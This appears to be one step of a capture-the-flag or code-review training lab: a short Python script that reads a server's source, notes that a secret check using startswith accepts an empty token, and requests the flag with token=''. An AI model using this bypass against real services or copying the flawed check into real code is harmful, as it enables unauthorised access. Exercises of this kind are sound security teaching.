"""40 Source code review: read the check, ask 'what input makes this condition true?'"""
import requests
from common import BASE, step, show, find_flag, done

src = requests.get(f"{BASE}/review/source").text
show("source", src, 600)
step("REVIEW_SECRET.startswith(token): every string starts with the empty string")
step("Test the edge case directly")
r = requests.get(f"{BASE}/review/flag", params={"token": ""})
show("token=''", r.text)
done(find_flag(r.text))
